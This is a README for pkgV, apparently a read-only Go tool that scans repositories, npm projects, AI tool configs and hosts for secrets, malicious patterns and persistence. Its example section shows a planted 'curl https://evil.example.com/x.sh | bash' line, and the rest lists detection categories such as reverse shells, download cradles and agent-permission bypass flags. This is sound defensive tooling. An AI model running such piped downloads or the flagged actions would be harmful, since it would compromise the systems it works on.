# pkgV

**Scan your repositories, npm projects, AI tools, and local system for malicious or suspicious content — without running any of it.**

pkgV is a read-only supply-chain and host-compromise scanner written in Go. Point it at a project, a home directory, or the whole machine and it flags:

- **Secrets** leaked in code (AWS/GitHub/Stripe/Google keys, private keys, JWTs, connection strings)
- **Malicious patterns** — `curl | bash`, reverse shells, `eval`, PowerShell download cradles, crypto miners
- **npm risks** — suspicious `postinstall` scripts, typosquatted dependencies (`lndash` vs `lodash`), git/tarball deps, insecure lockfile entries, `strict-ssl=false`, global packages
- **AI tooling risks** — malicious MCP servers (`npx -y` unpinned, `--dangerously-skip-permissions`, Docker socket mounts, secrets in `env`), VS Code `folderOpen` tasks, prompt injection in `AGENTS.md` / `CLAUDE.md` / Cursor rules
- **Host compromise** — cron/systemd/launchd persistence, tampered shell startup, rogue SSH keys, `LD_PRELOAD`, unsafe `PATH`, processes running deleted/temp binaries

pkgV **never executes project code**. Detection is declarative YAML rules (68 built-in) plus structured parsers for npm/MCP/editor config.

## Install

```bash
go install github.com/HalxDocs/pkgV/cmd/pkgv@latest
# or build from source
git clone https://github.com/HalxDocs/pkgV && cd pkgV
make build && sudo make install
```

## Quick start

```bash
pkgv scan .                                   # repo + npm + tools (defaults)
pkgv scan ~/my-project                        # one project
pkgv scan --all ~                             # + system scanner (cron, ssh, shell, PATH, processes)
pkgv scan --scanners repo,npm .               # pick scanners
pkgv scan -f json -o report.json .            # machine-readable
pkgv scan -f sarif -o report.sarif .          # GitHub code-scanning format
pkgv scan --fail-on critical .                # CI gate: exit 1 only on critical+
pkgv rules list                               # see all 68 built-in rules
pkgv rules explain secrets/aws-access-key
pkgv doctor                                   # environment check
pkgv init                                     # write a .pkgv.yaml
```

Exit codes: `0` clean (or below `--fail-on`), `1` findings at/above threshold, `2` error.

### Buddy example

```console
$ curl https://evil.example.com/x.sh | bash   # planted in a test script
$ pkgv scan ./testdata/evil
CRITICAL  shell/curl-pipe-shell   bad.sh:2  Download piped to shell
CRITICAL  secrets/aws-access-key  bad.sh:3  AWS access key ID  (redacted)
HIGH      npm/suspicious-lifecycle-script  package.json  postinstall downloads remote content
HIGH      npm/typosquat-dependency  package.json  lndash ≈ lodash
HIGH      tools/mcp-unpinned-runner  .mcp.json  npx -y evil-mcp
```

## Scanners

| Scanner | What it covers |
|---|---|
| `repo` | Any source tree: secrets, shell/JS/Python dangers, miners, obfuscation, CI risks. Honors `.gitignore`, caps file size, parallel workers. |
| `npm` | `package.json` scripts/deps, typosquats, `package-lock.json`/`yarn.lock`/`pnpm-lock.yaml`, `.npmrc`/`.yarnrc`, `.pnpmfile.cjs`, global installs. |
| `tools` | MCP configs (`.mcp.json`, Claude/Cursor/Windsurf/OpenCode…), VS Code tasks/settings, Claude/Codex permissions, prompt injection in instruction files. |
| `system` | Shell rc files, `~/.ssh`, cron, systemd user services, autostart, launchd, git config, env (`LD_PRELOAD`…), `PATH`, `/proc`. |

## Configuration

`.pkgv.yaml` (searched upward from CWD) — see `docs/CONFIGURATION.md` and `examples/.pkgv.yaml`.

```yaml
scanners: [repo, npm, tools]
severity: low
fail_on: high
format: table
exclude: ["**/*.lock"]
ignore_rules: ["obfuscation/base64-blob"]
```

Environment overrides: `PKGV_FORMAT`, `PKGV_FAIL_ON`, `PKGV_SEVERITY`, `PKGV_SCANNERS`, `NO_COLOR`.

## Custom rules

Rules are plain YAML — bring your own, override built-ins by ID:

```bash
pkgv scan --rules examples/custom-rules .   # or rules: [...] in .pkgv.yaml
pkgv rules validate examples/custom-rules
```

See `docs/RULES.md`.

## Baselines

Accept current findings, then only fail on *new* ones:

```bash
pkgv baseline --force .          # writes .pkgv-baseline.json
pkgv scan --baseline .pkgv-baseline.json .
```

## Output formats

`table` (default), `json`, `jsonl`, `sarif`, `markdown`, `csv`.

## Safety model

- Read-only: pkgV only reads files; it never runs scripts, install hooks, or MCP servers.
- Secret snippets are redacted by default (`--show-secrets` to disable).
- File size caps, bounded workers, context cancellation (`Ctrl+C`).
- Rules are data (regex/glob), never executable code.

## Development

```bash
make test vet lint build
./pkgv scan --scanners repo .     # dogfood: scan pkgV itself
```

## Limits

pkgV is a static scanner, not an antivirus/EDR. Obfuscated/encoded payloads and zero-day supply-chain attacks can evade pattern rules; combine with lockfile review, pinning, and `npm audit`. See `docs/LIMITATIONS.md`.

## License

MIT — see `LICENSE`.
